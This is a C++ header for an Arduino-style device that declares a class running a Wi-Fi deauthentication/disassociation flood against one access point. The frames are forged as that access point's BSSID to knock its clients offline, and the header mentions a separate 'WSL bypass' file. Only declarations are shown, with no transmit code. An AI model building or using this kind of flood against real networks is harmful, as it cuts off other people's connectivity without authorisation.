#pragma once
#include <Arduino.h>

// Continuous broadcast deauth/disassoc flood against one AP. Locks the
// radio onto `channel` and sprays management frames forged as that BSSID
// so associated clients drop. Requires the WSL bypass (WslBypass.cpp).
class DeauthFlood {
 public:
  void begin(const uint8_t *bssid, const char *ssid, uint8_t channel);
  void end();
  void tick();  // call once per render while active

  bool active() const { return active_; }
  uint32_t framesSent() const { return framesSent_; }
  uint8_t channel() const { return channel_; }
  const char *ssid() const { return ssid_; }

 private:
  void sendBurst();

  bool active_ = false;
  uint8_t bssid_[6] = {0};
  char ssid_[33] = {0};
  uint8_t channel_ = 1;
  uint32_t framesSent_ = 0;
  uint32_t lastTxMs_ = 0;
};
